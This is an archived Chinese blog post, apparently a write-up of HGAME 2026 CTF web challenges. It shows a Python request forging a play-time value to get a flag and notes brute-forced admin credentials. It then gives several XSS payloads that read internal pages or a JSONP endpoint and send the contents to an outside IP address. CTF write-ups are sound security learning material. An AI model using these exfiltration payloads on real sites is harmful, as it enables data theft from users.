---
title: 2026hgame
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/2026hgame
published_at: '2026-02-02'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- emo
summary: web 魔理沙的魔法目录 ai分析js，先拿到用户名与token\n1 2 localStorage.getItem('ctf_user') localStorage.getItem('ctf_token') 然后直接写代码传time超过3600就行\n1
  2 3 4 5 6 7 8 9 10 11 12 13 14...
license: 版权归原作者所有
content_hash: sha256:635a888cf8aa16d458e96dcdc28084e97cbd5488d51ffc831bc5bed9473cbf5d
---

> **原文标题**：2026hgame
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/2026hgame>
> **发布日期**：2026-02-02 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# web

## **魔理沙的魔法目录**

ai分析js，先拿到用户名与token

```
localStorage.getItem('ctf_user')
localStorage.getItem('ctf_token')
```

然后直接写代码传time超过3600就行

```
import requests

# 替换为你实际拿到的基础URL和Token
target = "http://cloud-big.hgame.vidar.club:31403"
token = "4578fe36-be89-46b2-8a5c-f61991e6f8ac" # 之前console拿到的
username = "player_75506" # 之前console拿到的

headers = {
    "Authorization": token,
    "Content-Type": "application/json"
}

# 直接告诉后端：我已经挂机了 1000000 秒
payload = {
    "username": username,
    "time": 1000000,
    "status": "success" # status 字段是代码中出现的备选字段
}

print("[*] 正在尝试瞬间刷时长...")
requests.post(f"{target}/record", json=payload, headers=headers)

print("[*] 正在领取 Flag...")
r = requests.get(f"{target}/check", headers=headers)
print(f"[!] 结果: {r.text}")
```

## **博丽神社的绘马挂**

一个登入框，直接爆破

```
adminstrator/root
```

![image-20260202150433045](./images/01.webp)

```
<img src=x onerror="fetch('/archives.html').then(r=>r.text()).then(t=>new Image().src='http://101.200.39.193:5000/log?f='+btoa(encodeURIComponent(t)))">
```

```
<img src=x onerror="fetch('/api/archives').then(r=>r.text()).then(t=>new Image().src='http://101.200.39.193:5000/flag?f='+btoa(t))">
```

```
<img src=x onerror="fetch('/api/search?q=hgame').then(r=>r.text()).then(t=>new Image().src='http://101.200.39.193:5000/res?f='+btoa(t))">
```

```gdscript3
<img src=x onerror="new Image().src='http://101.200.39.193:5000/ping';window.rd=d=>{new Image().src='http://101.200.39.193:5000/flag?f='+btoa(encodeURIComponent(JSON.stringify(d)))};var s=document.createElement('script');s.src='/api/search?q=&callback=rd';document.body.appendChild(s);">
```

```gdscript3
<img src=x onerror="window.rd=d=>{var s=JSON.stringify(d);var b=btoa(unescape(encodeURIComponent(s)));new Image().src='http://101.200.39.193:5000/flag?f='+b};var s=document.createElement('script');s.src='/api/search?q=&callback=rd';document.body.appendChild(s);">
```

```
<script src="1">
```
